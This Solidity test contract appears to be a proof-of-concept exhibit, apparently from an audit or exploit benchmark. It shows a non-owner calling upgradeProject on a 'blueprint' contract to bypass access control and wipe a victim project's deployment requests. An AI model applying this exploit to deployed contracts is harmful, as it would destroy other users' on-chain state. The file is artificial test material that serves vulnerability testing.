// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_421_L01_r1 is ExhibitHarness {
    address internal alice = address(0xA11CE1);
    bytes32 internal pid = keccak256("victim-project-421");

    function _setupProject() internal {
        vm.prank(alice);
        blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "https://server.example");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupProject();

        (, , bytes32[] memory beforeIds) = blueprint.getProjectInfo(pid);
        assertEq(beforeIds.length, 1, "setup: deployment request missing");

        bytes memory data = abi.encodeWithSelector(blueprint.upgradeProject.selector, pid);
        bool ok = _bypass("nonOwnerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "upgradeProject bypass failed");

        (, , bytes32[] memory afterIds) = blueprint.getProjectInfo(pid);
        assertEq(afterIds.length, 0, "deployment request id not nullified");
    }
}
